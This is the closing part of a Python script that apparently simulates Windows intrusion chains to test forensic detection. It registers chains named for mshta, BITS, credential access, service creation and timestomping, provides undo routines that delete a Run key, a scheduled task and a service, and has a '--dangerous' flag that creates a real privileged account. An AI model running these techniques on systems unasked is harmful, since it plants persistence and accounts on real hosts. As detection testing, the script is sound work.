        "service": "MiniDFIRSvc2",
        "paths": [str(payload), str(procdump), str(dump), str(implant)],
    }


def win_full_chain_2_undo(rec):
    run(["sc.exe", "delete", rec.get("service", "MiniDFIRSvc2")])
    for p in rec.get("paths", []):
        Path(p).unlink(missing_ok=True)


def win_full_chain_undo(rec):
    run(["reg", "delete", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
         "/v", rec.get("run_key", "UpdateSvc"), "/f"])
    run(["schtasks", "/delete", "/tn", rec.get("task", "UpdateSvcTask"), "/f"])
    import shutil
    for p in rec.get("paths", []):
        pp = Path(p)
        if pp.is_dir():
            shutil.rmtree(pp, ignore_errors=True)
        else:
            pp.unlink(missing_ok=True)


TECHNIQUES.append(
    ("CHAIN", "Full intrusion chain (lure -> implant -> persistence -> "
              "collection)", "MDF-C001/MDF-C004", "windows", False,
     win_full_chain, win_full_chain_undo))

TECHNIQUES.append(
    ("CHAIN2", "Hands-on-keyboard chain (mshta -> BITS -> cred -> service -> "
               "timestomp)", "MDF-C001/MDF-C003/service", "windows", False,
     win_full_chain_2, win_full_chain_2_undo))

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--list", action="store_true")
    ap.add_argument("--run", action="store_true")
    ap.add_argument("--cleanup", metavar="MANIFEST")
    ap.add_argument("--validate", metavar="MANIFEST")
    ap.add_argument("--case", help="case id, for --validate and --run")
    ap.add_argument("--out", default=None,
                    help="manifest path. Default: output/<CASE>/sim_manifest.json "
                         "when --case is given, else simulation.json. Keeping it "
                         "beside the case's report is what stops it being lost -- "
                         "and without it, --cleanup cannot undo what was planted.")
    ap.add_argument("--dangerous", action="store_true",
                    help="include techniques that create a real privileged account")
    a = ap.parse_args()

    if a.list:
        cmd_list()
    elif a.run:
        out = a.out
        if out is None:
            if a.case:
                d = Path(__file__).resolve().parent.parent / "output" / a.case
                d.mkdir(parents=True, exist_ok=True)
                out = str(d / "sim_manifest.json")
            else:
                out = "simulation.json"
        cmd_run(out, a.dangerous)
    elif a.cleanup:
        cmd_cleanup(a.cleanup)
    elif a.validate:
        if not a.case:
            print("--validate needs --case")
            return 1
        cmd_validate(a.validate, a.case)
    else:
        cmd_list()
        print("\nUse --run to execute, --validate to score, --cleanup to undo.")
    return 0


if __name__ == "__main__":
    sys.exit(main())